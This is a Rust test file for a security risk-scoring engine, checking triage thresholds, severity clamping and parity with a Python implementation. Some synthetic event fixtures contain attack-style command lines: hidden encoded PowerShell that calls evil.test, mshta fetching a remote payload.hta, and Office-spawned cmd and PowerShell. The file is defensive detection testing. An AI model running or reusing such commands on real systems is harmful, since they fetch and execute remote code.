use std::path::PathBuf;

use sentineltwin_analytics_bridge::{
    AnalyticsBridgePool, CyberDnaResult, MitreMatch, RiskCalculateRequest, SignalCorrelationResult,
    PROVISIONAL_MAX_CONCURRENT_CALLS,
};
use sentineltwin_risk::{GateEvaluation, RiskEngine};
use serde_json::{json, Value};

fn repo_root() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .unwrap()
        .parent()
        .unwrap()
        .to_path_buf()
}

struct ParityCase {
    name: &'static str,
    event: Value,
    cyberdna: Option<Value>,
    correlation: Option<Value>,
    mitre: Option<Value>,
}

#[test]
fn unit_evaluate_gate_boundaries() {
    let engine = RiskEngine::new();

    for (score, expected_triage, expected_decision, expected_prop) in [
        (0, "LOW", "LOG_ONLY", false),
        (24, "LOW", "LOG_ONLY", false),
        (25, "LOW", "LOG_ONLY", false),
        (29, "LOW", "LOG_ONLY", false),
        (30, "MEDIUM", "FLAG_SUSPICIOUS_ALERT", false),
        (49, "MEDIUM", "FLAG_SUSPICIOUS_ALERT", false),
        (50, "MEDIUM", "FLAG_SUSPICIOUS_ALERT", false),
        (69, "MEDIUM", "FLAG_SUSPICIOUS_ALERT", false),
        (70, "HIGH", "TRIGGER_PROPAGATION_ANALYSIS", true),
        (74, "HIGH", "TRIGGER_PROPAGATION_ANALYSIS", true),
        (75, "HIGH", "TRIGGER_PROPAGATION_ANALYSIS", true),
        (100, "HIGH", "TRIGGER_PROPAGATION_ANALYSIS", true),
    ] {
        let gate: GateEvaluation = engine.evaluate_gate(score);
        assert_eq!(gate.triage_level, expected_triage, "score={score}");
        assert_eq!(gate.gate_decision, expected_decision, "score={score}");
        assert_eq!(
            gate.trigger_propagation_analysis, expected_prop,
            "score={score}"
        );
    }
}

#[test]
fn unit_severity_boundaries_and_clamping() {
    let engine = RiskEngine::new();

    // 0 -> Low
    let low = engine.calculate_risk(&json!({}), None, None, None);
    assert_eq!(low.risk_score, 0);
    assert_eq!(low.severity, "Low");
    assert_eq!(low.triage_level, "LOW");

    // 25 -> Medium, still LOW triage gate (<= 29)
    let med_low_gate = engine.calculate_risk(
        &json!({
            "process_name": "powershell.exe",
            "parent_process": "WINWORD.EXE"
        }),
        None,
        None,
        None,
    );
    assert_eq!(med_low_gate.risk_score, 25);
    assert_eq!(med_low_gate.severity, "Medium");
    assert_eq!(med_low_gate.triage_level, "LOW");

    // 50 -> High, MEDIUM triage gate (30..=69)
    let high_med_gate = engine.calculate_risk(
        &json!({
            "process_name": "powershell.exe",
            "command_line": "powershell.exe -nop",
            "event_id": 4625,
            "user": "alice"
        }),
        None,
        None,
        None,
    );
    assert_eq!(high_med_gate.risk_score, 50);
    assert_eq!(high_med_gate.severity, "High");
    assert_eq!(high_med_gate.triage_level, "MEDIUM");

    // 75 -> Critical, HIGH triage gate (>= 70)
    let crit = engine.calculate_risk(
        &json!({
            "process_name": "powershell.exe",
            "command_line": "powershell.exe -enc AAAA",
            "parent_process": "WINWORD.EXE",
            "event_id": 4625,
            "user": "alice"
        }),
        None,
        None,
        None,
    );
    assert_eq!(crit.risk_score, 75);
    assert_eq!(crit.severity, "Critical");
    assert_eq!(crit.triage_level, "HIGH");
    assert!(crit.trigger_propagation_analysis);

    // > 100 clamps to 100
    let clamped = engine.calculate_risk(
        &json!({
            "process_name": "powershell.exe",
            "command_line": "powershell.exe -enc -w hidden -nop",
            "parent_process": "WINWORD.EXE",
            "event_id": 4625,
            "user": "alice"
        }),
        Some(&json!({
            "metric_key": "proc_rate",
            "z_score": 10.0,
            "is_anomaly": true,
            "peer_group": "workstation",
            "peer_z_score": 10.0,
            "peer_outlier": true,
            "drift_score": 100.0,
            "drift_detected": true
        })),
        Some(&json!({
            "entity_id": "host-1",
            "window_seconds": 300,
            "signal_count": 3,
            "has_correlation": true,
            "correlation_bonus_points": 25,
            "patterns_matched": [
                { "pattern": "Execution + Persistence", "points": 25, "detail": "multi-stage" }
            ]
        })),
        Some(&json!({
            "technique_id": "T1059.001",
            "technique_name": "PowerShell",
            "tactic": "Execution",
            "confidence": 0.9,
            "reason": "Matched PowerShell"
        })),
    );
    assert_eq!(clamped.risk_score, 100);
    assert_eq!(clamped.severity, "Critical");
    assert_eq!(clamped.triage_level, "HIGH");
}

#[tokio::test]
async fn golden_parity_against_python_risk_engine() {
    let pool = AnalyticsBridgePool::new(repo_root(), PROVISIONAL_MAX_CONCURRENT_CALLS).unwrap();
    let rust_engine = RiskEngine::new();

    let cases = vec![
        ParityCase {
            name: "benign empty event",
            event: json!({}),
            cyberdna: None,
            correlation: None,
            mitre: None,
        },
        ParityCase {
            name: "benign notepad process",
            event: json!({
                "event_id": 4688,
                "process_name": "notepad.exe",
                "command_line": "notepad.exe -enc should_not_trigger",
                "parent_process": "winword.exe",
                "user": "bob"
            }),
            cyberdna: None,
            correlation: None,
            mitre: None,
        },
        ParityCase {
            name: "event 4625 with missing user",
            event: json!({
                "event_id": 4625
            }),
            cyberdna: None,
            correlation: None,
            mitre: None,
        },
        ParityCase {
            name: "event 4625 with explicit user",
            event: json!({
                "event_id": 4625,
                "user": "svc_admin"
            }),
            cyberdna: None,
            correlation: None,
            mitre: None,
        },
        ParityCase {
            name: "script interpreter with multiple suspicious flags",
            event: json!({
                "event_id": 4688,
                "process_name": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "command_line": "powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgA https://evil.test",
                "parent_process": "services.exe"
            }),
            cyberdna: None,
            correlation: None,
            mitre: None,
        },
        ParityCase {
            name: "script interpreter with anomalous parent preserving casing",
            event: json!({
                "event_id": 4688,
                "process_name": "cmd.exe",
                "command_line": "cmd.exe /c whoami",
                "parent_process": "C:\\Program Files\\Microsoft Office\\WINWORD.EXE"
            }),
            cyberdna: None,
            correlation: None,
            mitre: None,
        },
        ParityCase {
            name: "cyberdna personal, peer, and drift min-clamping",
            event: json!({"event_id": 4688}),
            cyberdna: Some(json!({
                "entity_id": "WS-01",
                "peer_group": "finance",
                "metric_key": "auth_failures",
                "observation": 12.0,
                "mean": 2.0,
                "std_dev": 1.5,
                "z_score": 1.1,
                "is_anomaly": true,
                "peer_mean": 2.5,
                "peer_std_dev": 1.0,
                "peer_z_score": 1.5,
                "peer_deviation": 1.5,
                "peer_outlier": true,
                "drift_detected": true,
                "drift_score": 10.0
            })),
            correlation: None,
            mitre: None,
        },
        ParityCase {
            name: "cyberdna personal, peer, and drift max-clamping",
            event: json!({"event_id": 4688}),
            cyberdna: Some(json!({
                "entity_id": "WS-02",
                "peer_group": "engineering",
                "metric_key": "process_spawn",
                "observation": 50.0,
                "mean": 5.0,
                "std_dev": 2.0,
                "z_score": 6.5,
                "is_anomaly": true,
                "peer_mean": 4.0,
                "peer_std_dev": 1.5,
                "peer_z_score": 8.0,
                "peer_deviation": 8.0,
                "peer_outlier": true,
                "drift_detected": true,
                "drift_score": 95.0
            })),
            correlation: None,
            mitre: None,
        },
        ParityCase {
            name: "mitre only (20 pts -> Low severity, LOW gate)",
            event: json!({"event_id": 4688}),
            cyberdna: None,
            correlation: None,
            mitre: Some(json!({
                "technique_id": "T1059.001",
                "technique_name": "Command and Scripting Interpreter: PowerShell",
                "tactic": "Execution",
                "confidence": "High",
                "reason": "PowerShell execution detected"
            })),
        },
        ParityCase {
            name: "correlation enabled with multiple patterns + mitre",
            event: json!({"event_id": 4625, "user": "jdoe"}),
            cyberdna: None,
            correlation: Some(json!({
                "entity_id": "WS-01",
                "window_seconds": 300,
                "signal_count": 4,
                "has_correlation": true,
                "correlation_bonus_points": 30,
                "patterns_matched": [
                    { "pattern": "Brute Force + Execution", "severity": "High", "points": 20, "detail": "4625 followed by powershell" },
                    { "pattern": "Lateral Movement", "severity": "Medium", "points": 15, "detail": "SMB + WMI sequence" }
                ]
            })),
            mitre: Some(json!({
                "technique_id": "T1110",
                "technique_name": "Brute Force",
                "tactic": "Credential Access",
                "confidence": "High",
                "reason": "Repeated 4625 events"
            })),
        },
        ParityCase {
            name: "correlation disabled (has_correlation = false)",
            event: json!({"event_id": 4688}),
            cyberdna: None,
            correlation: Some(json!({
                "entity_id": "WS-01",
                "window_seconds": 300,
                "signal_count": 1,
                "has_correlation": false,
                "correlation_bonus_points": 0,
                "patterns_matched": [
                    { "pattern": "Ignored Pattern", "severity": "High", "points": 30, "detail": "should not count" }
                ]
            })),
            mitre: None,
        },
        ParityCase {
            name: "all signals combined exceeding 100 (clamped)",
            event: json!({
                "event_id": 4625,
                "user": "admin",
                "process_name": "mshta.exe",
                "command_line": "mshta.exe http://10.0.0.1/payload.hta",
                "parent_process": "OUTLOOK.EXE"
            }),
            cyberdna: Some(json!({
                "entity_id": "WS-99",
                "peer_group": "workstation",
                "metric_key": "net_conn",
                "observation": 100.0,
                "mean": 10.0,
                "std_dev": 3.0,
                "z_score": 5.0,
                "is_anomaly": true,
                "peer_mean": 12.0,
                "peer_std_dev": 2.5,
                "peer_z_score": 5.0,
                "peer_deviation": 5.0,
                "peer_outlier": true,
                "drift_detected": true,
                "drift_score": 60.0
            })),
            correlation: Some(json!({
                "entity_id": "WS-99",
                "window_seconds": 300,
                "signal_count": 5,
                "has_correlation": true,
                "correlation_bonus_points": 25,
                "patterns_matched": [
                    { "pattern": "Initial Access Chain", "severity": "Critical", "points": 25, "detail": "Outlook -> mshta" }
                ]
            })),
            mitre: Some(json!({
                "technique_id": "T1218.005",
                "technique_name": "Signed Binary Proxy Execution: Mshta",
                "tactic": "Defense Evasion",
                "confidence": "High",
                "reason": "mshta.exe invoked remote URL"
            })),
        },
    ];

    for case in cases {
        let req = RiskCalculateRequest {
            event: case.event.clone(),
            cyberdna_result: case
                .cyberdna
                .clone()
                .map(|v| serde_json::from_value::<CyberDnaResult>(v).unwrap()),
            correlation_result: case
                .correlation
                .clone()
                .map(|v| serde_json::from_value::<SignalCorrelationResult>(v).unwrap()),
            mitre_result: case
                .mitre
                .clone()
                .map(|v| serde_json::from_value::<MitreMatch>(v).unwrap()),
        };

        let cyberdna_val = req
            .cyberdna_result
            .as_ref()
            .map(|v| serde_json::to_value(v).unwrap());
        let correlation_val = req
            .correlation_result
            .as_ref()
            .map(|v| serde_json::to_value(v).unwrap());
        let mitre_val = req
            .mitre_result
            .as_ref()
            .map(|v| serde_json::to_value(v).unwrap());

        let py_out = pool
            .calculate_risk(req)
            .await
            .expect("Python RiskEngine call failed");

        let rust_out = rust_engine.calculate_risk(
            &case.event,
            cyberdna_val.as_ref(),
            correlation_val.as_ref(),
            mitre_val.as_ref(),
        );

        let py_json = serde_json::to_value(&py_out).unwrap();
        let rust_json = serde_json::to_value(&rust_out).unwrap();
        assert_eq!(
            rust_json, py_json,
            "Parity mismatch for case '{}':\nRust: {rust_json:#}\nPython: {py_json:#}",
            case.name
        );
    }
}
